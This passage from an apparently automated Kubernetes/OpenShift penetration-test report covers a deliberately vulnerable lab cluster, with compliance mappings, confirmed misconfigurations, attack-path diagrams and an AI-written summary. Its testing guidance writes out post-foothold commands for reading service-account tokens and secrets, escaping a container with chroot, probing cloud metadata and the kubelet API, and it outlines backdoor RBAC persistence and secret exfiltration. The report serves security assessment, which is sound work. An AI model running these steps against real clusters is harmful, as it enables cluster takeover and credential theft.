| Section 4 - RBAC: Restrict impersonation permissions | K8S-SEC-068 | CRITICAL |
| Section 4 - RBAC: Restrict webhook creation scope | K8S-SEC-087 | IMPORTANT |
| Section 5 - Secrets Management: Mount secrets as volumes, not env vars | K8S-SEC-009 | IMPORTANT |
| Section 5 - Secrets Management: Prevent secret leakage in logs | K8S-SEC-010 | CRITICAL |
| Section 6 - Network Separation: Encrypt all internal traffic | K8S-SEC-025 | IMPORTANT |
| Section 6 - Network Separation: Restrict egress traffic | K8S-SEC-027 | MODERATE |
| Section 6 - Network Separation: Use NetworkPolicies to restrict traffic | K8S-SEC-011 | IMPORTANT |

### PCI DSS 4.0

| Control | Findings | Severity |
|---------|----------|----------|
| 1.2 - Network segmentation controls | K8S-SEC-011, K8S-SEC-090 | IMPORTANT |
| 1.3.1 - Restrict inbound traffic to CDE | K8S-SEC-002 | CRITICAL |
| 10.3 - Audit trail records | K8S-SEC-010 | CRITICAL |
| 11.4.5 - Segmentation validation | K8S-SEC-011 | IMPORTANT |
| 2.2.1 - Secure configuration standards | K8S-SEC-003, K8S-SEC-001, K8S-SEC-061, K8S-SEC-006, K8S-SEC-095, K8S-SEC-101, K8S-SEC-087, K8S-SEC-088, K8S-SEC-060 | CRITICAL |
| 3.4 - Render PAN unreadable | K8S-SEC-009, K8S-SEC-010 | CRITICAL |
| 7.1 - Restrict access by business need | K8S-SEC-031, K8S-SEC-068, K8S-SEC-100, K8S-SEC-030, K8S-SEC-084 | CRITICAL |
| 7.2 - Access control system | K8S-SEC-031 | CRITICAL |
| 8.6 - Authentication mechanisms | K8S-SEC-068 | CRITICAL |

### HIPAA

| Control | Findings | Severity |
|---------|----------|----------|
| 164.312(a)(1) - Access Control | K8S-SEC-003, K8S-SEC-001, K8S-SEC-061, K8S-SEC-006, K8S-SEC-031, K8S-SEC-100, K8S-SEC-030, K8S-SEC-095, K8S-SEC-101, K8S-SEC-084, K8S-SEC-087, K8S-SEC-088, K8S-SEC-090, K8S-SEC-060 | CRITICAL |
| 164.312(a)(2)(iv) - Encryption | K8S-SEC-009 | IMPORTANT |
| 164.312(b) - Audit Controls | K8S-SEC-010 | CRITICAL |
| 164.312(d) - Authentication | K8S-SEC-068 | CRITICAL |
| 164.312(e)(1) - Transmission Security | K8S-SEC-002, K8S-SEC-011 | CRITICAL |

### SOC 2

| Control | Findings | Severity |
|---------|----------|----------|
| CC6.1 - Logical Access | K8S-SEC-003, K8S-SEC-001, K8S-SEC-061, K8S-SEC-006, K8S-SEC-031, K8S-SEC-068, K8S-SEC-100, K8S-SEC-030, K8S-SEC-095, K8S-SEC-101, K8S-SEC-084, K8S-SEC-087, K8S-SEC-088, K8S-SEC-060 | CRITICAL |
| CC6.3 - Role-Based Access | K8S-SEC-100, K8S-SEC-030, K8S-SEC-084 | CRITICAL |
| CC6.6 - System Boundaries | K8S-SEC-002, K8S-SEC-011, K8S-SEC-090 | CRITICAL |
| CC6.7 - Data Classification | K8S-SEC-009 | IMPORTANT |
| CC7.2 - Security Events | K8S-SEC-010 | CRITICAL |

## Verification Results

**14 CONFIRMED** | **279 POTENTIAL**

### Confirmed Findings

- **K8S-SEC-002** Uses HOST NETWORK - Pod can access host's network stack and sniff traffic — Pod confirmed hostNetwork=true at runtime
- **K8S-SEC-003** Uses HOST PID namespace - Can see and kill processes on the host — Pod confirmed hostPID=true at runtime
- **K8S-SEC-001** PRIVILEGED container - Has full access to host devices and can break container i — Container 'operator' confirmed privileged=true at runtime
- **K8S-SEC-061** Dangerous capability 'NET_RAW' added - Grants excessive privileges — Verified by active recon probe
- **K8S-SEC-061** Dangerous capability 'SYS_PTRACE' added - Grants excessive privileges — Verified by active recon probe
- **K8S-SEC-061** Dangerous capability 'SYS_ADMIN' added - Grants excessive privileges — Verified by active recon probe
- **K8S-SEC-001** SELinux label is spc_t (super privileged container) -- full host access — Container 'operator' confirmed privileged=true at runtime
- **K8S-SEC-025** Secret encryption at rest is not enabled -- secrets stored in plaintext in etcd  — Verified by active recon probe
- **K8S-SEC-025** Secret encryption at rest is not enabled -- secrets stored in plaintext in etcd  — Verified by active recon probe
- **K8S-SEC-061** Dangerous effective capabilities: CAP_CHOWN, CAP_DAC_OVERRIDE, CAP_FOWNER, CAP_K — Verified by active recon probe
- **K8S-SEC-061** Dangerous effective capabilities: CAP_CHOWN, CAP_DAC_OVERRIDE, CAP_FOWNER, CAP_K — Verified by active recon probe
- **K8S-SEC-061** Dangerous effective capabilities: CAP_CHOWN, CAP_DAC_OVERRIDE, CAP_FOWNER, CAP_K — Verified by active recon probe
- **K8S-SEC-027** Unrestricted egress - Pod can reach internet (IP: 34.196.240.194) — Verified by active recon probe
- **K8S-SEC-060** 20 SUID binary(ies) found (none in GTFOBins) — Verified by active recon probe

## Attack Paths

### Container Escape via Privileged + Host Filesystem

**Risk:** Unknown  
**Impact:** Full node compromise — read /etc/shadow, write SSH keys, access kubelet credentials

```mermaid
graph LR
    S0["Compromise vuln-operator/vuln-operator-5..."]
    S1["Use privileged container access to bypas..."]
    S0 --> S1
    S2["Access host filesystem via mounted sensi..."]
    S1 --> S2
    S3[["Escape container: read host credentials,..."]]
    S2 --> S3
```

**Exploitation Steps:**

1. Compromise vuln-operator/vuln-operator-5478d59848-j8lj2 via application vulnerability or supply chain attack
2. Use privileged container access to bypass all security controls
3. Access host filesystem via mounted sensitive path
4. Escape container: read host credentials, install persistence, pivot to other nodes

### Network Sniffing via Host Network + Host PID

**Risk:** Unknown  
**Impact:** Network traffic interception, access to host services including kubelet API on localhost

```mermaid
graph LR
    S0["Compromise vuln-operator/vuln-operator-5..."]
    S1["Sniff network traffic on all host interf..."]
    S0 --> S1
    S2["Access kubelet API on localhost:10250 to..."]
    S1 --> S2
    S3[["Extract service account tokens from othe..."]]
    S2 --> S3
```

**Exploitation Steps:**

1. Compromise vuln-operator/vuln-operator-5478d59848-j8lj2 which has host network access
2. Sniff network traffic on all host interfaces
3. Access kubelet API on localhost:10250 to list/exec into other pods
4. Extract service account tokens from other pods on the node

### Network Sniffing via Host Network + Host PID

**Risk:** Unknown  
**Impact:** Network traffic interception, access to host services including kubelet API on localhost

```mermaid
graph LR
    S0["Compromise vuln-operator/vuln-operator-5..."]
    S1["Sniff network traffic on all host interf..."]
    S0 --> S1
    S2["Access kubelet API on localhost:10250 to..."]
    S1 --> S2
    S3[["Extract service account tokens from othe..."]]
    S2 --> S3
```

**Exploitation Steps:**

1. Compromise vuln-operator/vuln-operator-5478d59848-j8lj2 which has host network access
2. Sniff network traffic on all host interfaces
3. Access kubelet API on localhost:10250 to list/exec into other pods
4. Extract service account tokens from other pods on the node

### Cluster Admin Takeover

**Risk:** Unknown  
**Impact:** Full cluster admin access — create/delete any resource, access all secrets, modify RBAC

```mermaid
graph LR
    S0["Compromise pod using service account bou..."]
    S1["Use SA token for full cluster API access"]
    S0 --> S1
    S2["Create backdoor ClusterRoleBindings for ..."]
    S1 --> S2
    S3[["Access all secrets and workloads across ..."]]
    S2 --> S3
```

**Exploitation Steps:**

1. Compromise pod using service account bound to cluster-admin
2. Use SA token for full cluster API access
3. Create backdoor ClusterRoleBindings for persistence
4. Access all secrets and workloads across all namespaces

### Operator RBAC Manipulation

**Risk:** Unknown  
**Impact:** Operator SA can modify RBAC — create cluster-admin bindings for persistence

```mermaid
graph LR
    S0["Compromise operator pod or its service a..."]
    S1["Use RBAC manipulation permissions to cre..."]
    S0 --> S1
    S2["Grant cluster-admin to attacker-controll..."]
    S1 --> S2
    S3[["Maintain persistent cluster access indep..."]]
    S2 --> S3
```

**Exploitation Steps:**

1. Compromise operator pod or its service account token
2. Use RBAC manipulation permissions to create new ClusterRoleBindings
3. Grant cluster-admin to attacker-controlled service account
4. Maintain persistent cluster access independent of operator

### Secret Exfiltration via SA Permissions + Egress

**Risk:** Unknown  
**Impact:** Cluster secrets exfiltrated to external attacker-controlled server

```mermaid
graph LR
    S0["Compromise any pod in vuln-operator with..."]
    S1["Use SA token to list/read secrets cluste..."]
    S0 --> S1
    S2[["Exfiltrate credentials via unrestricted ..."]]
    S1 --> S2
```

**Exploitation Steps:**

1. Compromise any pod in vuln-operator with overpermissioned service account
2. Use SA token to list/read secrets cluster-wide
3. Exfiltrate credentials via unrestricted egress to external endpoint

### Privilege Escalation via Root + SA RBAC (namespace-level)

**Risk:** Unknown  
**Impact:** Root container compromise leads to credential theft via overpermissioned SA

```mermaid
graph LR
    S0["Exploit vulnerability in vuln-operator/*..."]
    S1["Use root access to read SA token from /v..."]
    S0 --> S1
    S2[["Leverage SA permissions to access secret..."]]
    S1 --> S2
```

**Exploitation Steps:**

1. Exploit vulnerability in vuln-operator/* running as root
2. Use root access to read SA token from /var/run/secrets
3. Leverage SA permissions to access secrets or escalate RBAC

### Privilege Escalation via Root + SA RBAC (namespace-level)

**Risk:** Unknown  
**Impact:** Root container compromise leads to credential theft via overpermissioned SA

```mermaid
graph LR
    S0["Exploit vulnerability in vuln-operator/*..."]
    S1["Use root access to read SA token from /v..."]
    S0 --> S1
    S2[["Leverage SA permissions to access secret..."]]
    S1 --> S2
```

**Exploitation Steps:**

1. Exploit vulnerability in vuln-operator/* running as root
2. Use root access to read SA token from /var/run/secrets
3. Leverage SA permissions to access secrets or escalate RBAC

## Investigation Hypotheses

The following attack scenarios were identified from scan findings, ranked by realistic impact.

### [INVESTIGATE FIRST] Container Escape to Node
**Impact:** CRITICAL -- chroot /host gives full root on the node, no exploit needed  
**Why:** A privileged container with host filesystem mounted at / can escape with a single command. This is the highest-reliability container escape -- it works 100% of the time and requires no kernel exploits or CVEs.

**Recommended actions:**

1. Call verify(findings_json) on the privileged and hostPath findings to confirm at runtime
2. Check if this pod is externally reachable (if so, it's a direct external -> node root path)

### [INVESTIGATE FIRST] RBAC Self-Escalation to Cluster Admin
**Impact:** CRITICAL -- SA can grant itself any permission including cluster-admin  
**Why:** A service account has bind, escalate, or impersonate verbs. It can create a ClusterRoleBinding granting itself cluster-admin. If any pod using this SA is compromised, the attacker immediately has full cluster control.

**Recommended actions:**

1. Call verify(findings_json) to confirm the escalation verbs are active
2. Check which pods mount this SA and whether any are externally reachable

### [HIGH VALUE] Network Sniffing via Host Network
**Impact:** HIGH -- intercept all traffic on the node including other pods' credentials  
**Why:** A pod with hostNetwork shares the node's network stack. An attacker can run tcpdump to capture all traffic from other pods on the same node, including unencrypted database connections, API tokens, and internal service calls.

**Recommended actions:**

1. Call verify(findings_json) to confirm hostNetwork is active at runtime
2. Check if the pod also has hostPID (enables reading /proc/*/environ for credentials)

### [WORTH TESTING] Secret Exfiltration via Egress
**Impact:** HIGH -- read cluster secrets and send them to an attacker-controlled server  
**Why:** An overpermissioned SA with no NetworkPolicies blocking egress can read secrets and exfiltrate them. No network segmentation means the attacker's traffic blends with legitimate outbound connections.

**Recommended actions:**

1. Call active_recon(namespace) to test actual egress capability and confirm no NetworkPolicies
2. Call verify(findings_json) on the SA permission findings

## Log Scan Results

| Pod | Matched Patterns |
|-----|------------------|
| `vuln-operator/vuln-operator-5478d59848-j8lj2` | 'AWS Access Key', 'Generic Password/Token' |
| `vuln-workloads/vuln-app` | 'AWS Access Key', 'Generic Password/Token' |

*Raw log data was not transmitted. Only pattern match metadata is included.*

## Penetration Testing Reconnaissance Report

**Target:** Operator: vuln-operator  
**Date:** 2026-05-11 16:30:15

### Attack Surface Overview

| Vector | Count | Risk |
|--------|-------|------|
| Secrets | 4 | MODERATE |
| External Services | 1 | IMPORTANT |
| HTTP/HTTPS Endpoints | 1 | IMPORTANT |
| Secrets | 3 | MODERATE |

**Technologies Detected:** None identified

### External Attack Surface

#### Exposed Services (LoadBalancer / NodePort)

| Service | Type | Endpoint | Protocol | Target Port |
|---------|------|----------|----------|-------------|
| vuln-workloads/vuln-app | NodePort | `<any-node-ip>:30937` | TCP | 8080 |

**Testing Guidance:**

- Nmap: `nmap -p 30937 -sV -sC <target>`
- Check for unauthenticated access
- Test default credentials
- Enumerate service version for CVEs

#### HTTP/HTTPS Endpoints (Ingress / Routes)

| Name | URL | Backend | TLS |
|------|-----|---------|-----|
| vuln-workloads/vuln-app | http://vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com/ | vuln-app | **No** (HTTP only) |

**Testing Guidance:**

- Auth check: `curl -sk http://vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com/ -v`
- API probe: `curl -sk http://vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com//api/v1/status/config`
- Metrics: `curl -sk http://vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com/metrics`
- **No TLS** — traffic is unencrypted and sniffable

### Internal Reconnaissance

#### Service Accounts (5 found)

| Service Account | Secrets |
|-----------------|---------|
| vuln-operator/builder | 1 |
| vuln-operator/deployer | 1 |
| vuln-operator/vuln-operator-sa | 1 |
| vuln-workloads/builder | 1 |
| vuln-workloads/deployer | 1 |

**Testing Guidance:**

- Check SA permissions: `oc auth can-i --list --as=system:serviceaccount:<ns>:<sa>`
- SA token path: `/var/run/secrets/kubernetes.io/serviceaccount/token`

#### Secrets (7 found)

| Secret | Type |
|--------|------|
| vuln-operator/builder-dockercfg-xjwvb | kubernetes.io/dockercfg |
| vuln-operator/default-dockercfg-xzrmv | kubernetes.io/dockercfg |
| vuln-operator/deployer-dockercfg-2m67k | kubernetes.io/dockercfg |
| vuln-operator/vuln-operator-sa-dockercfg-7486z | kubernetes.io/dockercfg |
| vuln-workloads/builder-dockercfg-mrrbj | kubernetes.io/dockercfg |
| vuln-workloads/default-dockercfg-4xhql | kubernetes.io/dockercfg |
| vuln-workloads/deployer-dockercfg-995vp | kubernetes.io/dockercfg |

**Testing Guidance:**

- Read secrets: `oc get secret <name> -o jsonpath='{.data}'`
- Decode: `echo '<value>' | base64 -d`

### Operator & Cluster Testing Workflow

**Phase 1 — External Attack Surface:**

1. Browse all exposed routes for authentication requirements
2. Test API endpoints: `/api`, `/metrics`, `/healthz`
3. Scan exposed services: `nmap -sV -p <port> <ip>`

**Phase 2 — Post-Foothold:**

1. Read SA token: `cat /var/run/secrets/kubernetes.io/serviceaccount/token`
2. List permissions: `oc auth can-i --list`
3. Test cross-namespace: `oc get pods -n <other-namespace>`
4. Test container escape: `chroot /host /bin/bash` (if hostPath `/` is mounted)

**Phase 3 — Lateral Movement:**

1. Internal service discovery: `oc get services -A`
2. Cloud metadata: `curl -s http://169.254.169.254/latest/meta-data/`
3. Kubelet API: `curl -sk https://<node-ip>:10250/pods`

## Evidence Trail

**28 CONFIRMED** | **46 POTENTIAL**

### verify

- 🔴 `2026-05-11T16:27:44Z` **pod spec check (K8S-SEC-002)**
  - Result: Pod confirmed hostNetwork=true at runtime
  - Finding: K8S-SEC-002

- 🔴 `2026-05-11T16:27:44Z` **pod spec check (K8S-SEC-003)**
  - Result: Pod confirmed hostPID=true at runtime
  - Finding: K8S-SEC-003

- 🔴 `2026-05-11T16:27:44Z` **pod spec check (K8S-SEC-001)**
  - Result: Container 'operator' confirmed privileged=true at runtime
  - Finding: K8S-SEC-001

- 🔴 `2026-05-11T16:27:44Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:27:44Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:27:44Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🟡 `2026-05-11T16:27:45Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:45Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🔴 `2026-05-11T16:27:46Z` **pod spec check (K8S-SEC-001)**
  - Result: Container 'operator' confirmed privileged=true at runtime
  - Finding: K8S-SEC-001

- 🟡 `2026-05-11T16:27:46Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:27:47Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:27:47Z` **pod spec check (K8S-SEC-001)**
  - Result: Pod not found or inaccessible
  - Finding: K8S-SEC-001

- 🟡 `2026-05-11T16:27:48Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:48Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:49Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:49Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:50Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🔴 `2026-05-11T16:27:50Z` **verify K8S-SEC-025**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-025

- 🟡 `2026-05-11T16:27:50Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:27:51Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:51Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:27:51Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🔴 `2026-05-11T16:27:51Z` **verify K8S-SEC-025**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-025

- 🔴 `2026-05-11T16:27:51Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:27:51Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:27:51Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🟡 `2026-05-11T16:27:52Z` **oc auth can-i (K8S-SEC-033)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-033

- 🟡 `2026-05-11T16:27:52Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:53Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:53Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:53Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:54Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:54Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:55Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:27:56Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🔴 `2026-05-11T16:27:56Z` **verify K8S-SEC-027**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-027

- 🔴 `2026-05-11T16:27:56Z` **verify K8S-SEC-060**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-060

- 🔴 `2026-05-11T16:28:00Z` **pod spec check (K8S-SEC-002)**
  - Result: Pod confirmed hostNetwork=true at runtime
  - Finding: K8S-SEC-002

- 🔴 `2026-05-11T16:28:00Z` **pod spec check (K8S-SEC-003)**
  - Result: Pod confirmed hostPID=true at runtime
  - Finding: K8S-SEC-003

- 🔴 `2026-05-11T16:28:01Z` **pod spec check (K8S-SEC-001)**
  - Result: Container 'operator' confirmed privileged=true at runtime
  - Finding: K8S-SEC-001

- 🔴 `2026-05-11T16:28:01Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:28:01Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:28:01Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🟡 `2026-05-11T16:28:01Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:02Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🔴 `2026-05-11T16:28:02Z` **pod spec check (K8S-SEC-001)**
  - Result: Container 'operator' confirmed privileged=true at runtime
  - Finding: K8S-SEC-001

- 🟡 `2026-05-11T16:28:03Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:28:04Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:28:04Z` **pod spec check (K8S-SEC-001)**
  - Result: Pod not found or inaccessible
  - Finding: K8S-SEC-001

- 🟡 `2026-05-11T16:28:05Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:05Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:05Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:05Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:06Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🔴 `2026-05-11T16:28:06Z` **verify K8S-SEC-025**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-025

- 🟡 `2026-05-11T16:28:07Z` **oc auth can-i (K8S-SEC-030)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-030

- 🟡 `2026-05-11T16:28:07Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:07Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🟡 `2026-05-11T16:28:07Z` **oc auth can-i (K8S-SEC-031)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-031

- 🔴 `2026-05-11T16:28:07Z` **verify K8S-SEC-025**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-025

- 🔴 `2026-05-11T16:28:07Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:28:07Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🔴 `2026-05-11T16:28:07Z` **verify K8S-SEC-061**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-061

- 🟡 `2026-05-11T16:28:08Z` **oc auth can-i (K8S-SEC-033)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-033

- 🟡 `2026-05-11T16:28:08Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:09Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:09Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:09Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:09Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:10Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:10Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:28:10Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🔴 `2026-05-11T16:28:10Z` **verify K8S-SEC-027**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-027

- 🔴 `2026-05-11T16:28:10Z` **verify K8S-SEC-060**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-060

## Appendix

### Disclaimer

*This assessment covers Kubernetes/OpenShift configuration, RBAC, network policies, pod security, operator exploitation, and persistence mechanisms. Exposed credentials and cloud service connections are identified but not validated against external services. Container image CVE scanning and runtime behavior monitoring require additional tools (Trivy, Falco).*


---

## AI Analysis

### 1. Scope & Methodology

**Scope**
This penetration test analyzed a collection of offline configuration files and scan summaries representing the state of an OpenShift cluster. The assessment was limited to the data provided, which included:

*   **Namespaces in Scope:** `vuln-operator`, `vuln-workloads`, and cluster-wide RBAC configurations.
*   **Resources Analyzed:** A snapshot of Kubernetes/OpenShift resources (Pods, Deployments, ServiceAccounts, RBAC rules, Services, Routes, etc.) in JSON format.
*   **Offline Scan Summaries:**
    *   An offline log analysis summary identifying sensitive data in pod logs.
    *   A structured findings report detailing pod and container security misconfigurations.
    *   A summary of active warning-level cluster events.
*   **Platform Details:** The assessment assumes a managed OpenShift environment (ROSA) based on node hostnames, running a kernel version of `5.14.0-570.112.1.el9_6.x86_64`.

**Methodology**
The analysis was performed by a senior penetration tester simulating an attacker's perspective. The methodology involved:

1.  **Threat Modeling:** Identifying high-value targets and potential attack vectors based on the provided resources, starting with the `vuln-operator` namespace as a likely entry point.
2.  **Configuration Review:** A manual and tool-assisted review of all provided JSON/YAML definitions to identify security misconfigurations across RBAC, network policies, pod security, and secrets management.
3.  **Vulnerability Chaining:** Correlating individual low- and medium-risk findings to construct high-impact attack paths that could lead to privilege escalation, data exfiltration, and full cluster compromise.
4.  **Compliance Gap Analysis:** Mapping identified vulnerabilities to established security benchmarks, including NIST 800-53, CIS Kubernetes Benchmarks, and NSA/CISA guidance, to provide context for regulatory and audit requirements.

**Out of Scope**
The following activities were not performed as they require access to the live cluster environment or specialized tools not used in this offline analysis:

*   **Live Vulnerability Scanning (CVEs):** No active scanning of container images or running processes for Common Vulnerabilities and Exposures (CVEs) was performed, beyond the kernel vulnerability noted in the provided scan.
*   **Runtime Security Analysis:** Dynamic analysis of running processes, syscalls, or network traffic was not conducted.
*   **Application-Level Penetration Testing:** No testing of the applications running within the pods (e.g., OWASP Top 10) was performed.
*   **Mutual TLS (mTLS) Verification:** The enforcement of service mesh or mTLS policies was not verified.

---

### 2. Executive Summary

**Overall Risk Level: CRITICAL**

The cluster is in a critical state due to a cascade of severe misconfigurations centered around the `vuln-operator`. This operator is running with full node-level privileges and its associated Service Account is granted `cluster-admin`, providing a direct and trivial path for an attacker to achieve complete cluster compromise. Compounding this, multiple workloads are actively leaking cloud credentials and passwords in their logs, creating an immediate risk of data exfiltration and compromise of dependent infrastructure.

**Business Impact**
A compromise of this environment would allow an attacker to:
*   Gain full administrative control over the entire OpenShift cluster.
*   Access, modify, or exfiltrate any and all data processed by applications within the cluster, including the contents of the `appdata` database.
*   Steal AWS cloud credentials, potentially leading to the compromise of the underlying cloud account and incurring significant financial loss or data breaches.
*   Cause a complete denial of service by deleting workloads, modifying node configurations, or disrupting cluster operations.

**Severity Distribution**
| Severity | Count |
| :--- | :--- |
| 🚨 **CRITICAL** | 56 |
| ⚠️  **IMPORTANT** | 134 |
| ⚠️  **MODERATE** | 34 |
| ℹ️  **LOW** | 28 |

**Top 5 Findings Requiring Immediate Attention**
1.  **Cluster-Admin Service Account:** The `vuln-operator-sa` is bound to the `cluster-admin` role, granting it god-mode privileges across the entire cluster.
2.  **Privileged Container with Host Access:** The `vuln-operator` pod runs as `privileged` with the host filesystem mounted, enabling an immediate and trivial container escape to gain root on the worker node.
3.  **Sensitive Data Exposure in Logs:** AWS access keys and generic passwords were found in the logs of both the `vuln-operator` and `vuln-app` pods, creating a severe information disclosure risk.
4.  **RBAC Privilege Escalation via CRD:** A low-privileged service account has permissions to create custom resources that the over-privileged operator will then use to deploy privileged pods, creating a clear privilege escalation attack path.
